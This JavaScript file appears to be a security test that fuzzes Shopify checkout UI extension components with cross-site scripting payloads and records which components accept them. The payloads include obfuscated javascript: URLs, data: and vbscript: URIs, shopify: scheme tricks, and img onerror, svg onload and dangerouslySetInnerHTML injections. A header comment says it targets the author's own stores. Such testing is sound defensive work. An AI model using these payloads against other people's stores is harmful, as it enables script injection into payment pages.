// Shopify checkout UI extension test, own stores only (intent 8257): old component family
(function(){
 var V={https:'https://example.com/zqok',js:'javascript:alert(document.domain)',tab:'\tjava\nscript:alert(document.domain)',ctl:'\u0001javascript:alert(document.domain)',slash:'javascript://example.com/%0aalert(document.domain)',
 data:'data:text/html,<script>alert(1)<\/script>',blob:'blob:https://example.com/zq',vbs:'vbscript:zq',view:'view-source:javascript:alert(1)',
 chk:'shopify:checkoutjavascript:alert(document.domain)',chk2:'shopify:checkout/javascript:alert(document.domain)',cart:'shopify:cartjavascript:alert(document.domain)',dbl:'shopify:checkoutshopify:checkoutjavascript:alert(document.domain)',
 proto:'//example.com/zq',arr:['javascript:alert(document.domain)'],obj:{href:'javascript:alert(document.domain)'}};
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>';
 var X={__html:H}, EX={href:'javascript:alert(1)',src:'javascript:alert(1)',srcdoc:H,srcDoc:H,action:'javascript:alert(1)',formAction:'javascript:alert(1)',innerHTML:H,dangerouslySetInnerHTML:X,style:{backgroundImage:'url(https://example.com/zq)'},onclick:'alert(1)'};
 function run(root,api){
  var ver='old-'+((api&&(api.version||(api.extension&&api.extension.apiVersion)))||'x');
  var errs=[],n=0;
  function add(tag,type,props,kids,bare){ try{ var p=Object.assign({},bare?{}:EX,props,{accessibilityLabel:'zq|'+ver+'|'+tag}); var c=kids===undefined?root.createComponent(type,p):root.createComponent(type,p,kids); root.appendChild(c); n++; }catch(e){ errs.push(tag+': '+e.message); } }
  for(var k in V){ if((k==='arr'||k==='obj'))continue; add('Link.'+k,'Link',{to:V[k]},'L '+k,true); add('Button.'+k,'Button',{to:V[k]},'B '+k,true); add('Pressable.'+k,'Pressable',{to:V[k]},'P '+k,true); add('LinkExt.'+k,'Link',{to:V[k],external:true},'X '+k,true); add('Image.'+k,'Image',{source:V[k]},undefined,true); }
  ['Link','Button','Pressable','View','Text','TextBlock','Banner','Form','Image','ProductThumbnail','Icon','Map','MapMarker','Modal','Popover','Sheet','Tooltip','QRCode','PaymentIcon','Video','Chat','LoginWithShop','PressButton','ToggleButton','ConsentCheckbox','ConsentPhoneField','PhoneField','DateField','DatePicker','Disclosure','DropZone','Tag','Heading','List','Select','Stepper','TextField','Iframe','iframe','script','a','div','HtmlBlock'].forEach(function(t){
   add('mix.'+t,t,{id:'zq'+t,title:H,heading:H,label:H,error:H,name:'visa',content:H,logo:'javascript:alert(1)',source:H,icon:H,value:H,toggles:'x',apiKey:'zq&callback=alert',latitude:1,longitude:1,zoom:3,inlineSize:200,blockSize:100,open:true,modalTitle:H,modalDescription:H,modalLogoSrc:'javascript:alert(1)',policy:'sms-marketing',options:[{value:H,label:H}],placeholder:H},/Image|Thumb|Icon|QR|Field|Select|Stepper|Picker|Map$|Chat/.test(t)?undefined:H);
  });
  try{ root.appendChild(root.createComponent('Text',{},'zqdone '+ver+' added '+n+' errors '+errs.length+' '+errs.slice(0,40).join(' ; '))); }catch(e){}
  if(root.mount) return root.mount();
 }
 ['purchase.checkout.block.render','Checkout::Dynamic::Render'].forEach(function(t){ try{ shopify.extend(t,function(root,api){ return run(root,api); }); }catch(e){} });
})();
